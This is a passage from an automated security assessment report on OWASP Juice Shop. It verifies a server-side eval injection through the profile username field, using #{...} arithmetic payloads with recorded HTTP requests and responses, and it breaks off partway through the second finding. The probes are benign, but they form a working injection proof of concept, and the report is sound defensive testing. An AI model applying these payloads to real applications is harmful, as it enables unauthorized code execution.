| 🟥 **Verified**, medium confidence | 🔴 Critical, unchanged | CWE-95 · injection | not-reviewed | 2026-12-21 15:05 UTC | [F-008](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-008) |

**What the test showed:** Eval injection through username, because the answer holds the result of an expression sent in username.

- ✓ **Why this proves it:** Each answer holds the result of an expression the Verifier generated at random for it, so the backend evaluated the input.
- ✓ **All steps:** baseline input, steps 39, 49: 302; baseline input, read with /profile, steps 40, 50: 200; true condition, steps 41, 45, 51, 55: 302, the same answer; true condition, read with /profile, steps 42, 46, 52, 56: its result returned; false condition, steps 43, 47, 53, 57: 302, the same answer; false condition, read with /profile, steps 44, 48, 54, 58: its result returned. The Verifier generated the values at random.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `POST /profile` | account-1 | 302, 30 bytes |
| 4 | `GET /profile` | account-1 | 200, 5126 bytes |
| 5 | `POST /profile` | account-1 | 302, 30 bytes |
| 6 | `GET /profile` | account-1 | 200, 5124 bytes |
| 7 | `POST /profile` | account-1 | 302, 30 bytes |
| 8 | `GET /profile` | account-1 | 200, 5126 bytes |
| 9 | `POST /profile` | account-1 | 302, 30 bytes |
| 10 | `GET /profile` | account-1 | 200, 5124 bytes |
| 11 | `POST /profile` | account-1 | 302, 30 bytes |
| 12 | `GET /profile` | account-1 | 200, 5129 bytes |
| 13 | `POST /profile` | account-1 | 302, 30 bytes |
| 14 | `GET /profile` | account-1 | 200, 5127 bytes |
| 15 | `POST /profile` | account-1 | 302, 30 bytes |
| 16 | `GET /profile` | account-1 | 500, 1044 bytes |
| 17 | `POST /profile` | account-1 | 302, 30 bytes |
| … | 37 more in the HAR file | | |

##### Evidence images

![Evidence image evidence/T-008-5117ad971d4ab2ce-server-side-eval-of-user-profile-username-http-1.png](evidence/T-008-5117ad971d4ab2ce-server-side-eval-of-user-profile-username-http-1.png)

![Evidence image evidence/T-008-5117ad971d4ab2ce-server-side-eval-of-user-profile-username-http-2.png](evidence/T-008-5117ad971d4ab2ce-server-side-eval-of-user-profile-username-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-008-5117ad971d4ab2ce-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 49, 50, 51, 52, 53, 54, 55, 56, 57, 58.

```text
Test agent's account: An authenticated user set their profile username to a JavaScript expression wrapped in #{...} via POST /profile, then requested GET /profile. The server evaluated the expression server-side and rendered its arithmetic result in the page instead of the literal username, proving code execution via eval().
```

**Normal request · step 39** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Baseline: set username to a plain string
```

```http
POST /profile HTTP/1.1

email=vrf093ac262@example.com&username=vrf093ac262_user

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Normal request · step 40** · `GET /profile` as account-1 → 200, 5122 bytes

```text
Test agent: Baseline profile page before injection
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<!DOCTYPE html><html lang="en"><head><title>OWASP Juice Shop</title>
```

**Attack · step 41** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Set username to #{3862*6013} (true/positive expression)
```

```http
POST /profile HTTP/1.1

email=vrf093ac262@example.com&username=#{3862*6013}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Outcome · step 42** · `GET /profile` as account-1 → 200, 5109 bytes

```text
Test agent: Profile page shows evaluated product 23222206 instead of literal text
Verifier's observation: its result returned
⟦23222206⟧: result of server-side eval of 3862*6013
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦23222206⟧</p>
```

**Attack · step 43** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Set username to #{3862+6013} (false/negative expression)
```

```http
POST /profile HTTP/1.1

email=vrf093ac262@example.com&username=#{3862+6013}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Outcome · step 44** · `GET /profile` as account-1 → 200, 5105 bytes

```text
Test agent: Profile page shows evaluated sum 9875, distinct from the product
Verifier's observation: its result returned
⟦9875⟧: result of server-side eval of 3862+6013
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦9875⟧</p>
```

**Control · step 45** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Second true-expression pair #{3862*6014}
```

```http
POST /profile HTTP/1.1

email=vrf093ac262@example.com&username=#{3862*6014}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Control · step 46** · `GET /profile` as account-1 → 200, 5109 bytes

```text
Test agent: Page shows corresponding evaluated product 23226068
Verifier's observation: its result returned
⟦23226068⟧: second pair confirms arithmetic evaluation not coincidence
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦23226068⟧</p>
```

**Control · step 47** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Second false-expression pair #{3862+6014}
```

```http
POST /profile HTTP/1.1

email=vrf093ac262@example.com&username=#{3862+6014}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Control · step 48** · `GET /profile` as account-1 → 200, 5105 bytes

```text
Test agent: Page shows corresponding evaluated sum 9876
Verifier's observation: its result returned
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<p style="margin-top: 8px; color: #FFFFFF; text-align: center;">9876</p>
```

**Normal request · step 49** (baseline input) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: email=vrf093ac262@example.com
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦email=vrf093ac262%40example.com⟧&username=⟦vrf093ac262_user⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Normal request · step 50** (baseline input, read with /profile) · `GET /profile` as account-1 → 200, 5122 bytes

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

⟦HTTP/1.1 200 OK⟧
content-type: text/html; charset=utf-8

⟦<!DOCTYPE html><html lang="en"><head><title>OWASP Juice Shop</title><meta charset="utf-8"><meta name="description" content=""><meta name="keywords" content=""><meta name="viewport" content="width=device-width, initial-scale=1.0"><link rel="icon" type="image/x-icon"⟧ href="./assets/public/favicon_js.ico"><link rel="stylesheet" href="/vendor/beercss/beer.min.css"><link rel="stylesheet" href="/vendor/material-icons/material-icons.css"><link rel="stylesheet" href="./assets/public/css/roboto.css" type="text/css"><link rel="stylesheet" href="./assets/public/css/userProfile.css" type="text/css"><script type="module" src="/vendor/beercss/beer.min.js"></script><style>body { background: #303030 !important; color: #FFFFFF !important; }
article { background: #3e3e3e !important; }
button.fill { background-color: #4f6f7a !important; color: #FFFFFF !important; }
.profile-field label { color: #FFFFFF !important; font-size: 13px !important; display: block !important; margin-bottom: 4px; }
.profile-field
[…] excerpt; full record in HAR
```

**Attack · step 51** (true condition) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{3862*6013}
input, decoded: email=vrf093ac262@example.com
Compared with the normal request in step 39: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦email=vrf093ac262%40example.com⟧&username=⟦%23%7B3862%2A6013%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 52** (true condition, read with /profile) · `GET /profile` as account-1 → 200, 5109 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 40: same status 200; the answer differs (5122 → 5109 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]margin-right: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦23222206⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" 
[…] excerpt; full record in HAR
```

**Attack · step 53** (false condition) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{3862+6013}
input, decoded: email=vrf093ac262@example.com
Compared with the normal request in step 39: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦email=vrf093ac262%40example.com⟧&username=⟦%23%7B3862%2B6013%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 54** (false condition, read with /profile) · `GET /profile` as account-1 → 200, 5105 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 40: same status 200; the answer differs (5122 → 5105 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]margin-right: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦9875⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" meth
[…] excerpt; full record in HAR
```

**Attack · step 55** (true condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{3862*6014}
input, decoded: email=vrf093ac262@example.com
Compared with the normal request in step 39: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦email=vrf093ac262%40example.com⟧&username=⟦%23%7B3862%2A6014%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 56** (true condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5109 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 40: same status 200; the answer differs (5122 → 5109 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]margin-right: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦23226068⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" 
[…] excerpt; full record in HAR
```

**Attack · step 57** (false condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{3862+6014}
input, decoded: email=vrf093ac262@example.com
Compared with the normal request in step 39: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦email=vrf093ac262%40example.com⟧&username=⟦%23%7B3862%2B6014%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 58** (false condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5105 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 40: same status 200; the answer differs (5122 → 5105 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]margin-right: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦9876⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" meth
[…] excerpt; full record in HAR
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/profile` as code.
- **Test** — Recorded 52 HTTP responses, including responses to syntax-breaking and balanced inputs, true and false conditions.
- **Result** — Each control's freshly computed result appeared in its own answer.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /profile
Responses  baseline 302, 30 B · 200, 5122 B; crafted 302 · 200 · 500 · 302, 30 B · 200, 5109 B · 200, 5105 B

the agent said: "Setting username to a #{...} expression via POST /profile causes server-side eval executed on subsequent GET /profile, proven by arithmetic evaluation reflected in the rendered profile page."
```

</details>

Cross-run key `routes/userprofile.ts|code-eval` · files: `evidence/T-008-5117ad971d4ab2ce-exchanges.json`, `evidence/T-008-5117ad971d4ab2ce-poc.har`, `evidence/T-008-5117ad971d4ab2ce-server-side-eval-of-user-profile-username-http-1.png`, `evidence/T-008-5117ad971d4ab2ce-server-side-eval-of-user-profile-username-http-2.png` · [test details](#details-t-008)

<a id="t-050"></a>
#### 🟥 T-050 · Stored username evaluated with eval in profile page — routes/userProfile.ts:65

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | **🟠 High → 🔴 Critical** | CWE-94 · injection | not-reviewed | 2026-12-21 15:06 UTC | [F-050](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-050) |

**What the test showed:** Code injection through username, because the answer holds the result of an expression sent in username.

- ✓ **Why this proves it:** Each answer holds the result of an expression the Verifier generated at random for it, so the backend evaluated the input.
- ✓ **All steps:** baseline input, steps 39, 49: 302; baseline input, read with /profile, steps 40, 50: 200; true condition, steps 41, 45, 51, 55: 302, the same answer; true condition, read with /profile, steps 42, 46, 52, 56: its result returned; false condition, steps 43, 47, 53, 57: 302, the same answer; false condition, read with /profile, steps 44, 48, 54, 58: its result returned. The Verifier generated the values at random.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Rating changed:** confirmed with a checked proof: likelihood Medium → High, severity High → Critical.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 5 | `POST /profile` | account-1 | 302, 30 bytes |
| 6 | `GET /profile` | account-1 | 200, 5116 bytes |
| 7 | `POST /profile` | account-1 | 302, 30 bytes |
| 8 | `GET /profile` | account-1 | 200, 5114 bytes |
| 9 | `POST /profile` | account-1 | 302, 30 bytes |
| 10 | `GET /profile` | account-1 | 200, 5116 bytes |
| 11 | `POST /profile` | account-1 | 302, 30 bytes |
| 12 | `GET /profile` | account-1 | 200, 5114 bytes |
| 13 | `POST /profile` | account-1 | 302, 30 bytes |
| 14 | `GET /profile` | account-1 | 200, 5119 bytes |
| 15 | `POST /profile` | account-1 | 302, 30 bytes |
| 16 | `GET /profile` | account-1 | 200, 5117 bytes |
| 17 | `POST /profile` | account-1 | 302, 30 bytes |
| 18 | `GET /profile` | account-1 | 500, 1044 bytes |
| 19 | `POST /profile` | account-1 | 302, 30 bytes |
| … | 37 more in the HAR file | | |

##### Evidence images

![Evidence image evidence/T-050-stored-username-evaluated-with-eval-in-profile-page-http-1.png](evidence/T-050-stored-username-evaluated-with-eval-in-profile-page-http-1.png)

![Evidence image evidence/T-050-stored-username-evaluated-with-eval-in-profile-page-http-2.png](evidence/T-050-stored-username-evaluated-with-eval-in-profile-page-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-050-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 45, 46, 47, 48, 49, 50, 51, 52, 53, 54, 55, 56, 57, 58.

```text
Test agent's account: An attacker sets their username to #{global.vrf1f97cfb3=1,(7211*3973)}; the profile page later renders 28649303, the exact arithmetic product, proving the server evaluates attacker-supplied code with eval instead of just displaying the username.
```

**Normal request · step 39** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Baseline: set username to plain marker string
```

```http
POST /profile HTTP/1.1

username=vrf1f97cfb3

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Normal request · step 40** · `GET /profile` as account-1 → 200, 5112 bytes

```text
Test agent: Baseline profile page load, no computed value shown
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<!DOCTYPE html><html lang="en"><head><title>OWASP Juice Shop</title>
```

**Attack · step 41** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Set username to #{global.vrf1f97cfb3=1,(7211*3973)}
```

```http
POST /profile HTTP/1.1

username=#{global.vrf1f97cfb3=1,(7211*3973)}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Outcome · step 42** · `GET /profile` as account-1 → 200, 5132 bytes

```text
Test agent: Profile page renders the computed product in place of the username
Verifier's observation: its result returned
⟦28649303⟧: exact product of 7211*3973 computed server-side
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦28649303⟧</p>
```

**Control · step 43** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Set username to additive control #{global.vrf1f97cfb3=1,(7211+3973)}
```

```http
POST /profile HTTP/1.1

username=#{global.vrf1f97cfb3=1,(7211+3973)}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Control · step 44** · `GET /profile` as account-1 → 200, 5129 bytes

```text
Test agent: Profile page renders the sum instead of the product, confirming real evaluation
Verifier's observation: its result returned
⟦11184⟧: exact sum of 7211+3973, differing control proves evaluation not echo
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦11184⟧</p>
```

**Normal request · step 49** (baseline input) · `POST /profile` as account-1 → 302, 30 bytes

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=vrf1f97cfb3⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Normal request · step 50** (baseline input, read with /profile) · `GET /profile` as account-1 → 200, 5112 bytes

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

⟦HTTP/1.1 200 OK⟧
content-type: text/html; charset=utf-8

⟦<!DOCTYPE html><html lang="en"><head><title>OWASP Juice Shop</title><meta charset="utf-8"><meta name="description" content=""><meta name="keywords" content=""><meta name="viewport" content="width=device-width, initial-scale=1.0"><link rel="icon" type="image/x-icon"⟧ href="./assets/public/favicon_js.ico"><link rel="stylesheet" href="/vendor/beercss/beer.min.css"><link rel="stylesheet" href="/vendor/material-icons/material-icons.css"><link rel="stylesheet" href="./assets/public/css/roboto.css" type="text/css"><link rel="stylesheet" href="./assets/public/css/userProfile.css" type="text/css"><script type="module" src="/vendor/beercss/beer.min.js"></script><style>body { background: #303030 !important; color: #FFFFFF !important; }
article { background: #3e3e3e !important; }
button.fill { background-color: #4f6f7a !important; color: #FFFFFF !important; }
.profile-field label { color: #FFFFFF !important; font-size: 13px !important; display: block !important; margin-bottom: 4px; }
.profile-field
[…] excerpt; full record in HAR
```

**Attack · step 45** (true condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{global.vrf1f97cfb3=1,(7211*3974)}
input, decoded: username=#{global.vrf1f97cfb3=1,(7211*3974)}
Compared with the normal request in step 39: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=%23%7Bglobal.vrf1f97cfb3%3D1%2C%287211%2A3974%29%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 46** (true condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5132 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 40: same status 200; the answer differs (5112 → 5132 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]margin-right: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦28656514⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" 
[…] excerpt; full record in HAR
```

**Attack · step 47** (false condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{global.vrf1f97cfb3=1,(7211+3974)}
input, decoded: username=#{global.vrf1f97cfb3=1,(7211+3974)}
Compared with the normal request in step 39: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=%23%7Bglobal.vrf1f97cfb3%3D1%2C%287211%2B3974%29%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 48** (false condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5129 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 40: same status 200; the answer differs (5112 → 5129 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]margin-right: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦11185⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" met
[…] excerpt; full record in HAR
```

**Attack · step 51** (true condition) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{global.vrf1f97cfb3=1,(7211*3973)}
input, decoded: username=#{global.vrf1f97cfb3=1,(7211*3973)}
Compared with the normal request in step 39: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=%23%7Bglobal.vrf1f97cfb3%3D1%2C%287211%2A3973%29%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 52** (true condition, read with /profile) · `GET /profile` as account-1 → 200, 5132 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 40: same status 200; the answer differs (5112 → 5132 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]margin-right: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦28649303⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" 
[…] excerpt; full record in HAR
```

**Attack · step 53** (false condition) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{global.vrf1f97cfb3=1,(7211+3973)}
input, decoded: username=#{global.vrf1f97cfb3=1,(7211+3973)}
Compared with the normal request in step 39: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=%23%7Bglobal.vrf1f97cfb3%3D1%2C%287211%2B3973%29%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 54** (false condition, read with /profile) · `GET /profile` as account-1 → 200, 5129 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 40: same status 200; the answer differs (5112 → 5129 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]margin-right: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦11184⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" met
[…] excerpt; full record in HAR
```

**Attack · step 55** (true condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{global.vrf1f97cfb3=1,(7211*3974)}
input, decoded: username=#{global.vrf1f97cfb3=1,(7211*3974)}
Compared with the normal request in step 39: same status 302, the identical answer, compared in code over the whole body.
```

